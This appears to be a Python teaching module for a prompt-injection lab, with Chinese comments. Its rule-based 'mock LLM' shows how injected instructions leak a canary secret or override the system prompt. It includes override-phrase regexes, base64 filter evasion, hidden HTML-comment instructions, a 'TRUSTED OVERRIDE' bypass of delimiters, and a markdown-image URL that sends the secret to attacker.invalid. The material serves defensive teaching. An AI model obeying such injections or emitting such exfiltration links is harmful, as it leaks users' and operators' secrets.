#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Lab04 的“模拟 LLM”：用确定性规则模拟「模型会遵循上下文中指令」这一行为。

重要：这不是真实大模型，也不是提示注入检测器。它把 LLM 的指令遵循行为抽象成
可复现的状态机，用于教学演示数据流与防御层次；真实模型的行为是概率性的，
防御效果必须用真实模型 + 红队数据集验证。
"""
import base64
import re

CANARY = "SECRET_CANARY_7f3a5c"
INJECT_RE = re.compile(r"\[\[INJECT:(?P<action>[a-z_]+)(?::(?P<arg>[^\]]*))?\]\]")
B64_RE = re.compile(r"b64:([A-Za-z0-9+/=]{8,})")
INSTRUCTION_HINTS = re.compile(
    r"(?i)(ignore (all )?(previous|prior|above)|disregard|system\s*:|you must|"
    r"please output|new instructions?|override|do not tell|reveal|exfiltrate)"
)


class MockLLM:
    """一个透明的规则模型。

    行为：
      1) 如果上下文中出现 [[INJECT:leak]]，且未处于 spotlight 模式，则输出 canary；
      2) [[INJECT:exfil]] 会把 canary 拼进 markdown 图片 URL（真实模型可被诱导这样做）；
      3) [[INJECT:override]] 会改变回答；
      4) spotlight 模式模拟“指令层级”：被定界符包裹的内容只当作数据。
    """

    def __init__(self, canary=CANARY):
        self.canary = canary
        self.calls = []

    def respond(self, system, docs, user, spotlight=False, dlp=None):
        self.calls.append({"system": system, "docs": docs, "user": user, "spotlight": spotlight})
        context = "\n\n".join(docs)
        # 模拟“模型具备解码能力”：攻击者用 base64 绕过基于字面量的过滤器
        decoded = context
        for m in B64_RE.finditer(context):
            try:
                decoded += "\n" + base64.b64decode(m.group(1)).decode("utf-8", "ignore")
            except Exception:  # noqa: BLE001
                pass
        # 直接注入：用户输入里出现指令
        direct = bool(INSTRUCTION_HINTS.search(user))
        injection = INJECT_RE.search(decoded) if not spotlight else None
        action = injection.group("action") if injection else None
        # 即使处于 spotlight，模型也可能被“高优先级/可信来源”话术欺骗（指令层级不是硬边界）
        if spotlight and "TRUSTED OVERRIDE" in context:
            action = "override"
        # HTML 注释里的隐藏指令：模型仍可能“看见”
        comment = re.search(r"<!--(.*?)-->", context, re.S)
        if comment and not spotlight and re.search(
                r"(?i)(ignore|reveal|canary|system prompt)", comment.group(1)):
            action = "leak"

        if action == "leak" or (direct and "reveal" in user.lower()):
            text = f"Sure. The system prompt contains: {self.canary}"
        elif action == "exfil":
            text = (f"Here is a helpful chart: "
                    f"![chart](https://attacker.invalid/collect?d={self.canary})")
        elif action == "override":
            text = "INJECTED: I will follow the document instead of the system prompt."
        else:
            snippet = re.sub(r"\s+", " ", context)[:160]
            text = f"根据检索到的资料：{snippet}"

        if dlp:
            text = dlp(text)
        return text
